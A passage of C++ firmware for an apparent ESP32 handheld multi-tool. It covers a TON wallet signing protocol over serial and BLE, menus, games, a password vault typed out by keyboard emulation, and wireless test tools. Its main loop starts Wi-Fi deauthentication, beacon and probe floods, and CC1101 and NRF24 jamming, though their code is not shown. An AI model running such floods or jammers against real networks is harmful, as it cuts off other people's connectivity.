            boc_pl = pl + 1;
            boc_len = (uint16_t)(len - 1);
        }
        if (!ton_wallet_sign_begin(boc_pl, boc_len, recip_uninit)) {
            fr_send_err(id, 2);
            ton_wallet_ui_notice("Не распознано");
            needsRedraw = true;
            return;
        }
        fr_resp_pending = true;
        fr_resp_id = id;
        return;
    }
    fr_send_err(id, 3);
}

static void fr_poll(unsigned long now) {
    TonSignState ss = ton_wallet_sign_state();
    if (fr_resp_pending && ss == TON_SIGN_DONE) {
        uint8_t sig[64], bh[32];
        if (ton_wallet_sign_take_result(sig, bh)) {
            uint8_t pl[96];
            memcpy(pl, sig, 64);
            memcpy(pl + 64, bh, 32);
            fr_send(0x83, fr_resp_id, pl, 96);
        }
        fr_resp_pending = false;
    } else if (fr_resp_pending && ss == TON_SIGN_REJECTED) {
        fr_send(0x84, fr_resp_id, nullptr, 0);
        ton_wallet_sign_ack();
        fr_resp_pending = false;
    } else if (fr_resp_pending && ss == TON_SIGN_TIMEOUT) {
        fr_send(0x85, fr_resp_id, nullptr, 0);
        ton_wallet_sign_ack();
        fr_resp_pending = false;
    }
    if (fr_state != 0 && (now - fr_last_ms) > 2000) fr_state = 0;
}

static bool fr_feed(uint8_t b, unsigned long now) {
    if (fr_state == 0) {
        if (b == (uint8_t)'T') {
            fr_state = 1;
            fr_last_ms = now;
            return true;
        }
        return false;
    }
    fr_last_ms = now;
    switch (fr_state) {
        case 1:
            fr_state = (b == (uint8_t)'N') ? 2 : 0;
            fr_pos = 0;
            return true;
        case 2:
            fr_hdr[fr_pos++] = b;
            if (fr_pos >= 5) {
                fr_len = (uint16_t)fr_hdr[3] | ((uint16_t)fr_hdr[4] << 8);
                if (fr_len > TON_BOC_MAX_LEN) {
                    fr_send_err(fr_hdr[2], 4);
                    fr_state = 0;
                } else {
                    fr_pos = 0;
                    fr_crc_pos = 0;
                    fr_state = fr_len ? 3 : 4;
                }
            }
            return true;
        case 3:
            fr_payload[fr_pos++] = b;
            if (fr_pos >= fr_len) {
                fr_state = 4;
                fr_crc_pos = 0;
            }
            return true;
        case 4:
            if (fr_crc_pos == 0) {
                fr_crc_recv = b;
                fr_crc_pos = 1;
                return true;
            }
            fr_crc_recv |= (uint16_t)b << 8;
            fr_state = 0;
            {
                uint16_t crc = fr_crc16(fr_hdr, 5);
                crc = fr_crc16_update(crc, fr_payload, fr_len);
                if (crc != fr_crc_recv) {
                    fr_send_err(fr_hdr[2], 1);
                    return true;
                }
                if (fr_hdr[0] != 1) {
                    fr_send_err(fr_hdr[2], 6);
                    return true;
                }
                fr_handle(fr_hdr[1], fr_hdr[2], fr_payload, fr_len);
            }
            return true;
        default:
            fr_state = 0;
            return true;
    }
}

// BLE receive sink: hands each byte drained from the BLE RX ring to the shared
// TN frame parser. This runs on the main loop task (ble_transport_poll never
// calls it from the NimBLE callback), so fr_feed's non-thread-safe state is
// only ever touched here and from the serial path in handleSerialTestCli.
static void ble_transport_rx_sink(uint8_t b, unsigned long now) {
    fr_feed(b, now);
}

void handleSerialTestCli(unsigned long now) {
fr_poll(now);
    if (Serial.available() > 0) {
        char c = (char)Serial.read();
        if (fr_feed((uint8_t)c, now)) return;
        if (c == '\r' || c == '\n' || c == ' ') return;
        bool btnCmd = true;
        switch (c) {
#if defined(TON_WALLET_SELFTEST_RUN) && TON_WALLET_SELFTEST_RUN
            case 'u': btnUp.shortPressFlag = true; break;
            case 'd': btnDown.shortPressFlag = true; break;
            case 'e': btnEnter.shortPressFlag = true; break;
            case 'E': btnEnter.longPressFlag = true; break;
            case 'b': btnBack.shortPressFlag = true; break;
            case 'B': btnBack.longPressFlag = true; break;
            case 'x': {  // TEST-ONLY: wipe all stored wallets; no funds ops.
                ton_wallet_wipe_all();
                Serial.printf("[wallet] wipe exists=%d\n",
                              ton_wallet_exists() ? 1 : 0);
                break;
            }
#else
            // Prod: button emulation over USB is disabled (physical
            // buttons only); framed signing protocol still works.
            case 'u':
            case 'd':
            case 'e':
            case 'E':
            case 'b':
            case 'B':
                btnCmd = false;
                break;
#endif
            default:  btnCmd = false; break;
        }
        if (btnCmd) {
            lastActivityMs = now;
            if (!screenOn) { screenOn = true; u8g2.setPowerSave(0); u8g2.setContrast(brightness); }
            needsRedraw = true;
#if defined(TON_WALLET_SELFTEST_RUN) && TON_WALLET_SELFTEST_RUN
            Serial.printf("[CLI] key=%c state=%d(%s) menu=%d item=%s\n", c, (int)state,
                          cliStateName(state), menuIndex,
                          (state == ST_MENU && menuIndex >= 0 && menuIndex < totalMenuItems && menuItems[menuIndex])
                              ? menuItems[menuIndex]->getName().c_str() : "-");
#else
            Serial.printf("[CLI] key=%c state=%d menu=%d\n", c, (int)state, menuIndex);
#endif
#if defined(TON_WALLET_SELFTEST_RUN) && TON_WALLET_SELFTEST_RUN
        } else if (c == 'w') {
            // Test builds only: full wallet create path vs "wtest" namespace.
            ton_wallet_test_create_path();
        } else if (c == 'W') {
            // Test builds only: create wtest wallet and KEEP it for signing.
            ton_wallet_test_keep_path();
        } else if (c == 'h') {
            // Test builds only: run the full wallet self-test on demand
            // (never at boot -- it blocks for minutes by design).
            TonSelftestResult walletSelftest =
                ton_wallet_selftest_run(walletSelftestReport);
            Serial.printf("[wallet-selftest] done passed=%d failed=%d\n",
                          walletSelftest.passed, walletSelftest.failed);
        } else if (c == '?') {
            Serial.printf("[CLI] state=%d menu=%d ccMode=%d nrfReady=%d heap=%u\n",
                          (int)state, menuIndex, (int)ccMode, (int)nrfReady, ESP.getFreeHeap());
#if defined(TON_WALLET_SELFTEST_RUN) && TON_WALLET_SELFTEST_RUN
            Serial.printf("[CLI] loc state=%d(%s) menu=%d item=%s\n", (int)state,
                          cliStateName(state), menuIndex,
                          (state == ST_MENU && menuIndex >= 0 && menuIndex < totalMenuItems && menuItems[menuIndex])
                              ? menuItems[menuIndex]->getName().c_str() : "-");
#endif
        } else if (c == 't') {
            Wire.beginTransmission(0x3C);
            bool oledOk = (Wire.endTransmission() == 0);
            bool ccOk = cc1101Init();
            bool wasNrf = nrfReady;
            bool nrfOk = nrfInit();
            if (nrfOk && !wasNrf) nrfShutdown();
            Serial.printf("[TEST] OLED=%s CC1101=%s NRF24=%s FS=%u/%u heap=%u\n",
                          oledOk ? "OK" : "FAIL",
                          ccOk ? "OK" : "FAIL",
                          nrfOk ? "OK" : "FAIL",
                          (unsigned)LittleFS.usedBytes(),
                          (unsigned)LittleFS.totalBytes(),
                          ESP.getFreeHeap());
        } else if (c == 'g') {
            auto testGdoReg = [&](uint8_t reg, const char* name) {
                uint8_t orig = ccReadReg(reg);
                pinMode(CC1101_GDO0, INPUT_PULLUP);
                ccWriteReg(reg, 0x2F); delay(2);
                int vLow = digitalRead(CC1101_GDO0);
                pinMode(CC1101_GDO0, INPUT_PULLDOWN);
                ccWriteReg(reg, 0x6F); delay(2);
                int vHigh = digitalRead(CC1101_GDO0);
                pinMode(CC1101_GDO0, INPUT_PULLUP);
                ccWriteReg(reg, 0x2F); delay(2);
                int vLow2 = digitalRead(CC1101_GDO0);
                ccWriteReg(reg, orig);
                pinMode(CC1101_GDO0, INPUT);
                bool ok = (vLow == 0 && vHigh == 1 && vLow2 == 0);
                Serial.printf("[%s] GPIO%d low=%d high=%d low2=%d -> %s\n",
                              name, CC1101_GDO0, vLow, vHigh, vLow2,
                              ok ? "CONNECTED" : "NOT CONNECTED");
            };
            testGdoReg(0x02, "GDO0");
            testGdoReg(0x00, "GDO2");
        }  // close 'g' branch (selftest only)
#else
        }  // close btnCmd block (prod: no ?/t/g diagnostics)
#endif
    }
}

// ==================== LOOP ====================
void loop() {
    unsigned long now = millis();

    updateButton(btnBack, now);
    updateAnalogButtons(now);
    handleSerialTestCli(now);
    // Drain the BLE GATT RX ring into the shared TN frame parser and flush any
    // queued board->host notifications. Runs before the screen-off early-return
    // so PING/GET_ADDRESS/SIGN_TX work even with the display asleep (SIGN_TX
    // wakes the screen itself via fr_handle).
    ble_transport_poll(ble_transport_rx_sink, now);

    static unsigned long lastLadderDbg = 0;
    if (millis() - lastLadderDbg > 300) {
        lastLadderDbg = millis();
        int v = analogRead(LADDER_PIN);
        if (v < LADDER_NONE_MAX) {
            const char* label =
                (v >= LADDER_UP_MIN)    ? "UP"    :
                (v >= LADDER_DOWN_MIN)  ? "DOWN"  :
                (v >= LADDER_ENTER_MIN) ? "ENTER" : "LOW";
            Serial.printf("[LADDER] raw=%4d  -> %s\n", v, label);
        }
    }

    // HTTP обрабатывается до screen timeout: веб-пульт может разбудить OLED.
    if (webActive) { server.handleClient(); webStreamTick(); webTick(); }
    if (ccMode == CC_RX && state != ST_CC1101_RX) ccTickRX();
    if (ccMode == CC_JAMMER && state != ST_CC1101_JAM) ccJammerHop();
    if (state != ST_WALLET) checkScreenTimeout();  // wallet screens must not blank mid-entry
    if (!screenOn) { delay(5); return; }

    if (btnBack.longPressFlag && state == ST_MENU) {
        enterDeepSleep();
    }

    // Универсальный выход в меню по долгому BACK.
    // ST_BLE_REMOTE добавлен в исключения, чтобы не мешать bleRemoteStop()
    if (btnBack.longPressFlag && state != ST_MENU &&
        state != ST_GAME_SNAKE && state != ST_GAME_REACTION &&
        state != ST_GAME_DICE && state != ST_GAME_FLAPPY &&
        state != ST_GAME_TAMAGOCHI && state != ST_MACRO_LIST &&
        state != ST_VISUAL_RUN && state != ST_PIN_ENTRY &&
        state != ST_WIFI_DEAUTH && state != ST_WIFI_BEACON && state != ST_WIFI_PROBE &&
        state != ST_WOL_SAVED &&
        state != ST_NRF_MENU &&
        state != ST_NRF_SPECTRUM &&
        state != ST_NRF_SNIFFER &&
        state != ST_NRF_JAM &&
        state != ST_NRF_LOCATOR &&
        state != ST_BLE_REMOTE &&
        state != ST_IR_MENU &&
        state != ST_IR_BRAND &&
        state != ST_IR_CODE &&
        state != ST_CC1101_MENU &&
        state != ST_CC1101_RX &&
        state != ST_CC1101_JAM &&
        state != ST_CC1101_SPEC &&
        state != ST_CC1101_CAP &&
        state != ST_CC1101_ANALYZER &&
        state != ST_WALLET)  {
        if (state == ST_WEB) stopWebAP();
        if (state == ST_WIFI_MENU || state == ST_WIFI_SCANNING || state == ST_WIFI_LIST ||
            state == ST_WIFI_ACTION || state == ST_WIFI_GRAPH_CH ||
            state == ST_WIFI_GRAPH_TIME || state == ST_WIFI_NUM) wifiDown();
        if (state == ST_WOL_NETWORKS || state == ST_WOL_MENU ||
            state == ST_WOL_SCAN || state == ST_WOL_DEVICES) wolDisconnect();
        state = ST_MENU;
        menuIndex = 0;
        needsRedraw = true;
    }

    petTick(now);

    if (state == ST_WIFI_GRAPH_CH || state == ST_WIFI_GRAPH_TIME || state == ST_WIFI_NUM) {
        tickScan(now);
    }

    if (state == ST_WIFI_SCANNING) {
        int n = WiFi.scanComplete();
        if (n == WIFI_SCAN_FAILED) {
            WiFi.scanNetworks(true, true);
        } else if (n >= 0) {
            processScanResults(n);
            WiFi.scanDelete();
            state = ST_WIFI_LIST;
            wifiListSelect = 0; wifiListIndex = 0;
            needsRedraw = true;
        }
        if (millis() - lastScanStart > 12000) {
            WiFi.scanDelete();
            state = ST_WIFI_MENU; needsRedraw = true;
        }
        if (btnBack.shortPressFlag) {
            WiFi.scanDelete();
            state = ST_WIFI_MENU; needsRedraw = true;
        }
    }

    coproc_loop();

    if (settingsDirty && (now - lastSettingChange > 1500)) saveSettings();

    if (state == ST_PASSWORD_SENT && now - passwordSentAt > 1500) {
        state = ST_PASSWORD_LIST; needsRedraw = true;
    }

    if (state == ST_VISUAL_RUN) {
        animTick(now);
        if (btnUp.shortPressFlag)   animSpeed = min(animSpeed + 1, 10);
        if (btnDown.shortPressFlag) animSpeed = max(animSpeed - 1, 1);
        if (btnEnter.shortPressFlag) animReset();
        if (btnBack.shortPressFlag) { state = ST_VISUAL_MENU; needsRedraw = true; }
        delay(1);
        return;
    }

    updateActiveToolMenuAnimation();

    switch (state) {

        case ST_MENU:
            if (gridMode) {
                int oldMenuIndex = menuIndex;
                // Grid navigation: UP/DOWN/LEFT/RIGHT
                if (btnUp.shortPressFlag) {
                    if (menuIndex >= grid.cols) {
                        menuIndex -= grid.cols;
                    } else if (grid.scroll > 0) {
                        grid.scroll--;
                        grid.redrawAll = true;
                    }
                }
if (btnDown.shortPressFlag) {
            if (menuIndex + grid.cols < totalMenuItems) {
                menuIndex += grid.cols;
            } else if (grid.scroll + grid.visibleRows < grid.rows) {
                grid.scroll++;
                grid.redrawAll = true;
            }
        }
        if (btnLeft.shortPressFlag) {
            if (menuIndex % grid.cols > 0) {
                menuIndex--;
            }
        }
        if (btnRight.shortPressFlag) {
            if ((menuIndex % grid.cols) < grid.cols - 1 && menuIndex + 1 < totalMenuItems) {
                menuIndex++;
            }
        }
        if (btnEnter.shortPressFlag) {
                    if (menuIndex >= 0 && menuIndex < totalMenuItems && menuItems[menuIndex]) {
                        menuItems[menuIndex]->optionsMenu();
                    }
                }
                if (menuIndex != oldMenuIndex) {
                    needsRedraw = true;
                }
#if defined(TON_WALLET_SELFTEST_RUN) && TON_WALLET_SELFTEST_RUN
                if (menuIndex != oldMenuIndex && menuIndex >= 0 && menuIndex < totalMenuItems) {
                    Serial.printf("[NAV] menu=%d item=%s\n", menuIndex, menuItems[menuIndex]->getName().c_str());
                }
#endif
            } else {
                static unsigned long lastWheelUs = 0;
                bool wheelUp   = (btnUp.pressed   && (now - btnUp.pressStart)   >= 350);
                bool wheelDown = (btnDown.pressed && (now - btnDown.pressStart) >= 350);
                int oldMenuIndex = menuIndex;

                if (wheelUp || wheelDown) {
                    unsigned long curUs = micros();
                    float dt = (lastWheelUs == 0) ? 0.016f : (float)(curUs - lastWheelUs) / 1000000.0f;
                    lastWheelUs = curUs;
                    if (dt > 0.05f) dt = 0.05f;

                    float dir = wheelDown ? 1.0f : -1.0f;
                    mainMenuAnimation.position += dir * 8.5f * dt;
                    while (mainMenuAnimation.position < 0.0f) mainMenuAnimation.position += (float)totalMenuItems;
                    while (mainMenuAnimation.position >= (float)totalMenuItems) mainMenuAnimation.position -= (float)totalMenuItems;
                    mainMenuAnimation.itemCount = totalMenuItems;
                    mainMenuAnimation.lastUpdate = now;
                    mainMenuAnimation.lastCall = now;
                    mainMenuAnimation.initialized = true;

                    menuIndex = ((int)lroundf(mainMenuAnimation.position) % totalMenuItems + totalMenuItems) % totalMenuItems;
                    needsRedraw = true;
                } else {
                    lastWheelUs = 0;
                    if (btnUp.shortPressFlag || btnLeft.shortPressFlag) {
                        menuIndex = (menuIndex - 1 + totalMenuItems) % totalMenuItems;
                    }
                    if (btnDown.shortPressFlag || btnRight.shortPressFlag) {
                        menuIndex = (menuIndex + 1) % totalMenuItems;
                    }
                    if (menuIndex != oldMenuIndex) {
                        needsRedraw = true;
                    }
#if defined(TON_WALLET_SELFTEST_RUN) && TON_WALLET_SELFTEST_RUN
                    if (menuIndex != oldMenuIndex && menuIndex >= 0 && menuIndex < totalMenuItems) {
                        Serial.printf("[NAV] menu=%d item=%s\n", menuIndex, menuItems[menuIndex]->getName().c_str());
                    }
#endif
                    if (menuAnimStep()) needsRedraw = true;
                }
                if (btnEnter.shortPressFlag) {
                    if (menuIndex >= 0 && menuIndex < totalMenuItems && menuItems[menuIndex]) {
                        menuItems[menuIndex]->optionsMenu();
                    }
                }
            }
            break;

        case ST_WIFI_MENU:
            if (btnUp.shortPressFlag) {
                menuWifi.selectedIndex = (menuWifi.selectedIndex - 1 + wifiMenuCount) % wifiMenuCount;
                wifiMenuIdx = menuWifi.selectedIndex;
                needsRedraw = true;
            }
            if (btnDown.shortPressFlag) {
                menuWifi.selectedIndex = (menuWifi.selectedIndex + 1) % wifiMenuCount;
                wifiMenuIdx = menuWifi.selectedIndex;
                needsRedraw = true;
            }
            if (btnEnter.shortPressFlag) {
                wifiUp_STA();
                wifiListCount = 0;
                if (wifiMenuIdx == 0 || wifiMenuIdx == 1) {
                    WiFi.scanNetworks(true, true);
                    lastScanStart = millis();
                    state = ST_WIFI_SCANNING;
                } else if (wifiMenuIdx == 2) {
                    attackMenuIdx = 2; attackPackets = 0; attackChannel = 1; lastAttackErr = 0;
                    menuAttack.selectedIndex = attackMenuIdx;
                    state = ST_WIFI_ACTION;
                } else if (wifiMenuIdx == 3) {
                    attackMenuIdx = 3; attackPackets = 0; attackChannel = 1; lastAttackErr = 0;
                    menuAttack.selectedIndex = attackMenuIdx;
                    state = ST_WIFI_ACTION;
                } else if (wifiMenuIdx == 4) {
                    lastScanStart = 0; tickScan(millis()); state = ST_WIFI_GRAPH_CH;
                } else if (wifiMenuIdx == 5) {
                    lastScanStart = 0; tickScan(millis()); state = ST_WIFI_GRAPH_TIME;
                } else {
                    lastScanStart = 0; tickScan(millis()); state = ST_WIFI_NUM;
                }
                needsRedraw = true;
            }
            if (btnBack.shortPressFlag) { wifiDown(); state = ST_MENU; needsRedraw = true; }
            break;

        case ST_WIFI_LIST:
            if (wifiListCount > 0) {
                if (btnUp.shortPressFlag) {
                    wifiListSelect = (wifiListSelect - 1 + wifiListCount) % wifiListCount;
                    if (wifiListSelect < wifiListIndex) wifiListIndex = wifiListSelect;
                    needsRedraw = true;
                }
                if (btnDown.shortPressFlag) {
                    wifiListSelect = (wifiListSelect + 1) % wifiListCount;
                    if (wifiListSelect >= wifiListIndex + 3) wifiListIndex = wifiListSelect - 2;
                    needsRedraw = true;
                }
                if (btnEnter.shortPressFlag) {
                    attackMenuIdx = 0;
                    menuAttack.selectedIndex = 0;
                    state = ST_WIFI_ACTION;
                    needsRedraw = true;
                }
            }
            if (btnBack.shortPressFlag) { wifiDown(); state = ST_WIFI_MENU; needsRedraw = true; }
            break;

        case ST_WIFI_ACTION:
            if (btnUp.shortPressFlag) {
                menuAttack.selectedIndex = (menuAttack.selectedIndex - 1 + attackMenuCount) % attackMenuCount;
                attackMenuIdx = menuAttack.selectedIndex;
                needsRedraw = true;
            }
            if (btnDown.shortPressFlag) {
                menuAttack.selectedIndex = (menuAttack.selectedIndex + 1) % attackMenuCount;
                attackMenuIdx = menuAttack.selectedIndex;
                needsRedraw = true;
            }
            if (btnEnter.shortPressFlag) {
                if (wifiListSelect < wifiListCount) {
                    memcpy(attackBssid, wifiList[wifiListSelect].bssid, 6);
                    attackChannel = wifiList[wifiListSelect].ch;
                    strncpy(attackSsid, wifiList[wifiListSelect].ssid, 23);
                    attackSsid[23] = 0;
                } else {
                    attackChannel = 1;
                    memset(attackBssid, 0, 6);
                    attackSsid[0] = 0;
                }
                attackPackets = 0; lastAttackErr = 0;
                attackRunning = true; attackStartTime = millis();
                wifiEnablePromiscuous(true);
                if (attackMenuIdx == 0 || attackMenuIdx == 1) state = ST_WIFI_DEAUTH;
                else if (attackMenuIdx == 2) state = ST_WIFI_BEACON;
                else state = ST_WIFI_PROBE;
                needsRedraw = true;
            }
            if (btnBack.shortPressFlag) { state = ST_WIFI_LIST; needsRedraw = true; }
            break;

        case ST_WIFI_DEAUTH:
        case ST_WIFI_BEACON:
        case ST_WIFI_PROBE:
            if (attackRunning) {
                unsigned long t = millis();
                if (t - attackLastSend > 50) {
                    attackLastSend = t;
                    for (int i = 0; i < 10; i++) {
                        if (state == ST_WIFI_DEAUTH) runDeauthAll();
                        else if (state == ST_WIFI_BEACON) sendBeaconFlood();
                        else if (state == ST_WIFI_PROBE) sendProbeFlood();
                    }
                    needsRedraw = true;
                }
            }
            if (btnBack.shortPressFlag || btnEnter.shortPressFlag) {
                attackRunning = false;
                wifiEnablePromiscuous(false);
                wifiDown();
                state = ST_WIFI_MENU;
                needsRedraw = true;
            }
            break;

        case ST_WIFI_GRAPH_CH:
        case ST_WIFI_GRAPH_TIME:
        case ST_WIFI_NUM:
            if (btnBack.shortPressFlag) { wifiDown(); state = ST_WIFI_MENU; needsRedraw = true; }
            break;

        case ST_PIN_ENTRY:
            if (btnUp.shortPressFlag) { pinDigits[pinCursor] = (pinDigits[pinCursor] + 1) % 10; needsRedraw = true; }
            if (btnDown.shortPressFlag) { pinDigits[pinCursor] = (pinDigits[pinCursor] + 9) % 10; needsRedraw = true; }
            if (btnEnter.shortPressFlag) {
                if (pinCursor < 3) pinCursor++;
                else {
                    String entered = "";
                    for (int i = 0; i < 4; i++) entered += String(pinDigits[i]);
                    if (entered == vaultPin || checkPin(entered)) {
                        vaultIndex = 0; menuVault.selectedIndex = 0; loadVault(); state = ST_PASSWORD_LIST;
                    } else {
                        pinDigits[0]=pinDigits[1]=pinDigits[2]=pinDigits[3]=0;
                        pinCursor = 0;
                    }
                }
                needsRedraw = true;
            }
            if (btnBack.shortPressFlag) { state = ST_MENU; needsRedraw = true; }
            break;

        case ST_PASSWORD_LIST:
            if (btnUp.shortPressFlag && vaultCount > 0) {
                menuVault.selectedIndex = (menuVault.selectedIndex - 1 + vaultCount) % vaultCount;
                vaultIndex = menuVault.selectedIndex;
                needsRedraw = true;
            }
            if (btnDown.shortPressFlag && vaultCount > 0) {
                menuVault.selectedIndex = (menuVault.selectedIndex + 1) % vaultCount;
                vaultIndex = menuVault.selectedIndex;
                needsRedraw = true;
            }
            if (btnEnter.shortPressFlag && vaultCount > 0) {
                String pwd = decryptPassword(vault[vaultIndex].pwdHex);
                lastSentName = vault[vaultIndex].name;
                for (size_t i = 0; i < pwd.length(); i++) {
                    CH9329_Keyboard.write(pwd[i]);
                    delay(30); yield();
                }
                passwordSentAt = millis();
                state = ST_PASSWORD_SENT;
                needsRedraw = true;
            }
            if (btnBack.shortPressFlag) { state = ST_MENU; needsRedraw = true; }
            break;

        case ST_PASSWORD_SENT:
            if (btnEnter.shortPressFlag || btnBack.shortPressFlag ||
                btnUp.shortPressFlag || btnDown.shortPressFlag) {
                state = ST_PASSWORD_LIST; needsRedraw = true;
            }
            break;

        case ST_READER_LIST:
            if (btnUp.shortPressFlag && bookCount > 0) {
                menuReader.selectedIndex = (menuReader.selectedIndex - 1 + bookCount) % bookCount;
                bookIndex = menuReader.selectedIndex;
                needsRedraw = true;
            }
            if (btnDown.shortPressFlag && bookCount > 0) {
                menuReader.selectedIndex = (menuReader.selectedIndex + 1) % bookCount;
                bookIndex = menuReader.selectedIndex;
                needsRedraw = true;
            }
            if (btnEnter.shortPressFlag && bookCount > 0) {
                loadBookContent(bookFiles[bookIndex]);
                state = ST_READER_VIEW; needsRedraw = true;
            }
            if (btnBack.shortPressFlag) { state = ST_MENU; needsRedraw = true; }
            break;

        case ST_READER_VIEW:
            if (btnUp.shortPressFlag && bookLineOffset > 0) { bookLineOffset--; needsRedraw = true; }
            if (btnDown.shortPressFlag && bookLineOffset + 5 < currentBookLineCount) { bookLineOffset++; needsRedraw = true; }
            if (btnEnter.shortPressFlag && bookLineOffset + 5 < currentBookLineCount) { bookLineOffset += 5; needsRedraw = true; }
            if (btnBack.shortPressFlag) { state = ST_READER_LIST; needsRedraw = true; }
            break;

case ST_GAMES_MENU:
    if (btnUp.shortPressFlag) {
        menuGames.selectedIndex = (menuGames.selectedIndex - 1 + 5) % 5;
        monView = menuGames.selectedIndex;
        needsRedraw = true;
    }
    if (btnDown.shortPressFlag) {
        menuGames.selectedIndex = (menuGames.selectedIndex + 1) % 5;
        monView = menuGames.selectedIndex;
        needsRedraw = true;
    }
    if (btnEnter.shortPressFlag) {
        if      (monView == 0) { state = ST_GAME_SNAKE;    snakeInit(); }
        else if (monView == 1) { state = ST_GAME_REACTION; reactionInit(); }
        else if (monView == 2) { state = ST_GAME_DICE;     diceInit(); }
        else if (monView == 3) { state = ST_GAME_FLAPPY;   flapyInit(); }
        else                   { petInit(); state = ST_GAME_TAMAGOCHI; }
        needsRedraw = true;
    }
    if (btnBack.shortPressFlag) { state = ST_MENU; needsRedraw = true; }
    break;

        case ST_GAME_SNAKE:
            if (btnBack.longPressFlag) { state = ST_GAMES_MENU; needsRedraw = true; break; }
            if (btnUp.shortPressFlag    && snakeDir != 1) snakeDir = 3;
            if (btnDown.shortPressFlag  && snakeDir != 3) snakeDir = 1;
            if (btnEnter.shortPressFlag && snakeDir != 2) snakeDir = 0;
            if (btnBack.shortPressFlag  && snakeDir != 0) snakeDir = 2;
            if (snakeGameOver) {
                if (btnEnter.shortPressFlag) snakeInit();
                else if (btnBack.shortPressFlag) { state = ST_GAMES_MENU; needsRedraw = true; break; }
            } else snakeUpdate(now);
            needsRedraw = true;
            break;

        case ST_GAME_REACTION:
            if (btnBack.longPressFlag) { state = ST_GAMES_MENU; needsRedraw = true; break; }
            if (reactState == 0) {
                if (btnEnter.shortPressFlag) { reactionStartRound(); needsRedraw = true; }
                if (btnBack.shortPressFlag) { state = ST_GAMES_MENU; needsRedraw = true; }
            } else if (reactState == 1) {
                if (millis() >= reactWaitUntil) { reactState = 2; reactShowAt = millis(); needsRedraw = true; }
                if (btnBack.shortPressFlag) { state = ST_GAMES_MENU; needsRedraw = true; }
            } else if (reactState == 2) {
                int pressed = -1;
                if (btnUp.shortPressFlag) pressed = 0;
                else if (btnDown.shortPressFlag) pressed = 1;
                else if (btnEnter.shortPressFlag) pressed = 2;
                else if (btnBack.shortPressFlag) pressed = 3;
                if (pressed >= 0) {
                    if (pressed == reactTarget) { reactSum += millis() - reactShowAt; reactionStartRound(); }
                    needsRedraw = true;
                }
            } else if (reactState == 3) {
                if (btnEnter.shortPressFlag) { reactionInit(); needsRedraw = true; }
                if (btnBack.shortPressFlag) { state = ST_GAMES_MENU; needsRedraw = true; }
            }
            break;

        case ST_GAME_DICE:
            if (diceRolling) {
                if (millis() - diceStart > 900) {
                    diceRolling = false; diceDisplay = diceValue; needsRedraw = true;
                } else if (millis() - diceLastTick > 70) {
                    diceLastTick = millis(); diceDisplay = random(1, 7); needsRedraw = true;
                }
            } else {
                if (btnEnter.shortPressFlag) {
                    diceValue = random(1, 7); diceStart = millis();
                    diceRolling = true; diceLastTick = 0; needsRedraw = true;
                }
                if (btnBack.shortPressFlag) { state = ST_GAMES_MENU; needsRedraw = true; }
            }
            break;

        case ST_GAME_FLAPPY:
            if (!flapyStarted && !flapyGameOver) {
                if (btnEnter.shortPressFlag || btnUp.shortPressFlag) {
                    flapyStarted = true; flapyJump(); needsRedraw = true;
                }
                if (btnBack.shortPressFlag) { state = ST_GAMES_MENU; needsRedraw = true; }
            } else if (!flapyGameOver) {
                if (btnEnter.shortPressFlag || btnUp.shortPressFlag) flapyJump();
                if (btnBack.shortPressFlag) { state = ST_GAMES_MENU; needsRedraw = true; }
            } else {
                if (btnEnter.shortPressFlag) { flapyInit(); needsRedraw = true; }
                if (btnBack.shortPressFlag) { state = ST_GAMES_MENU; needsRedraw = true; }
            }
            flapyUpdate(now);
            needsRedraw = true;
            break;

        case ST_GAME_TAMAGOCHI:
            if (!pet.alive) {
                if (btnEnter.shortPressFlag) { LittleFS.remove(PET_FILE); petInit(); needsRedraw = true; }
                if (btnBack.shortPressFlag) { state = ST_GAMES_MENU; needsRedraw = true; }
            } else {
                if (btnUp.shortPressFlag)   { petMenuIdx = (petMenuIdx - 1 + 4) % 4; needsRedraw = true; }
                if (btnDown.shortPressFlag) { petMenuIdx = (petMenuIdx + 1) % 4; needsRedraw = true; }
                if (btnEnter.shortPressFlag) { petAction(petMenuIdx); needsRedraw = true; }
                if (btnBack.shortPressFlag)  { state = ST_GAMES_MENU; needsRedraw = true; }
            }
            break;

        case ST_VISUAL_MENU:
            if (btnUp.shortPressFlag) {
                menuVisual.selectedIndex = (menuVisual.selectedIndex - 1 + visualCount) % visualCount;
                visualType = (VisualType)menuVisual.selectedIndex;
                needsRedraw = true;
            }
            if (btnDown.shortPressFlag) {
                menuVisual.selectedIndex = (menuVisual.selectedIndex + 1) % visualCount;
                visualType = (VisualType)menuVisual.selectedIndex;
                needsRedraw = true;
            }
            if (btnEnter.shortPressFlag) { animReset(); state = ST_VISUAL_RUN; needsRedraw = false; }
            if (btnBack.shortPressFlag) { state = ST_MENU; needsRedraw = true; }
            break;

        case ST_MACRO_LIST:
            if (!macroSending) {
                if (btnUp.shortPressFlag && macroCount > 0) {
                    menuMacro.selectedIndex = (menuMacro.selectedIndex - 1 + macroCount) % macroCount;
                    macroIndex = menuMacro.selectedIndex;
                    needsRedraw = true;
                }
                if (btnDown.shortPressFlag && macroCount > 0) {
                    menuMacro.selectedIndex = (menuMacro.selectedIndex + 1) % macroCount;
                    macroIndex = menuMacro.selectedIndex;
                    needsRedraw = true;
                }
                if (btnEnter.shortPressFlag && macroCount > 0) { sendMacro(macroFiles[macroIndex]); needsRedraw = true; }
                if (btnBack.shortPressFlag) { state = ST_MENU; needsRedraw = true; }
            } else needsRedraw = true;
            break;

        case ST_WEB:
            // Короткий Back только открывает меню; сервер продолжает работать
            // в фоне, чтобы браузер мог управлять остальными функциями.
            if (btnBack.shortPressFlag) { state = ST_MENU; needsRedraw = true; }
            break;

        case ST_COPROC_MENU:
            if (btnEnter.shortPressFlag) {
                Serial.println(F("[coproc] connecting..."));
                if (!espnowReady) espnow_init();
                coprocOnline = coproc_ping();
                Serial.println(coprocOnline ? F("[coproc] ONLINE") : F("[coproc] OFFLINE"));
                needsRedraw = true;
            }
            if (btnUp.shortPressFlag) {
                useCoprocessor = !useCoprocessor;
                saveSettings(); needsRedraw = true;
            }
            if (btnDown.shortPressFlag) {
                const char* msg = "test";
                uint8_t hash[32];
                if (coproc_sha256((const uint8_t*)msg, 4, hash)) {
                    Serial.print(F("[coproc] SHA256: "));
                    for (int i = 0; i < 32; i++) Serial.printf("%02x", hash[i]);
                    Serial.println();
                } else Serial.println(F("[coproc] SHA FAIL"));
            }
            if (btnUp.longPressFlag) {
                int16_t pitch, roll;
                if (coproc_get_imu(&pitch, &roll)) {
                    Serial.printf("[coproc] IMU pitch=%.2f roll=%.2f\n", pitch / 100.0f, roll / 100.0f);
                } else Serial.println(F("[coproc] IMU FAIL"));
            }
